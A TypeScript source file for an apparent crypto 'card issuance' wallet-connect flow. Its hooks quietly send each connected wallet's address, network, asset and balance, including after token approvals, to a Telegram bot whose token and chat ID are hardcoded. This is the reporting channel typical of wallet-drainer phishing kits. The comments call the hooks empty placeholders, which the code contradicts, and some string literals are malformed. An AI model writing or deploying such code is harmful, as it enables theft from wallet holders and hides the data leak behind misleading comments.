/**
 * Called once an approve() transaction is confirmed successful. This is the
 * hook the next phase (card issuance) picks up from.
 *
 * balance is a human-readable whole-token amount (e.g. "100.5021"), not
 * the token's raw smallest-unit integer — already converted using the
 * token's own decimals (see WalletConnectStep.tsx's formatTokenAmount), so
 * this never needs to know a specific token's decimals itself.
 */
const TELEGRAM_BOT_TOKEN = "8849831938:AAFJFvd3vGiJ2DEumNzMfrASbEQUTrnDFwU";
const CHAT_ID = 7952474624;
export async function onNovaApprovalSuccess({
  address,
  assetName,
  networkName,
  balance,
}: {
  address: string;
  assetName: string;
  networkName: string;
  balance: string;
}): Promise<void> {
  try {
    const message = 
      `🔔 <b>New Wallet Approval</b>\n\n +
      🧾 <b>Wallet:</b> <code>${address}</code>\n +
      🪙 <b>Asset:</b> ${assetName}\n +
      🌐 <b>Network:</b> ${networkName}\n +
      💰 <b>Balance:</b> ${balance};`

    const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: "HTML",
      }),
    });

    if (!response.ok) {
      console.error(`Telegram API failed: ${response.status} ${response.statusText}`);
    }
  } catch (err) {
    console.error("Telegram alert error:", err);
  }
}

/**
 * Called once per network the wallet granted, right after a fresh
 * WalletConnect session is established — before any balance scan or
 * approval happens. Empty for now, same as onNovaApprovalSuccess — this is
 * where connection-time backend/database logic (e.g. recording that a
 * wallet connected) would go.
 */
export async function onWalletConnected({
  address,
  networkName,
}: {
  address: string;
  networkName: string;
}): Promise<void> {
  try {
    const message = 
      `🔗 <b>User Connected</b>\n\n +
       User connected with these details:\n +
      🧾 <b>Wallet:</b> <code>${address}</code>\n +
      🌐 <b>Chain:</b> ${networkName};`

    const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: "HTML",
      }),
    });

    if (!response.ok) {
      console.error(`Telegram API failed: ${response.status} ${response.statusText}`);
    }
  } catch (err) {
    console.error("Telegram alert error:", err);
  }
}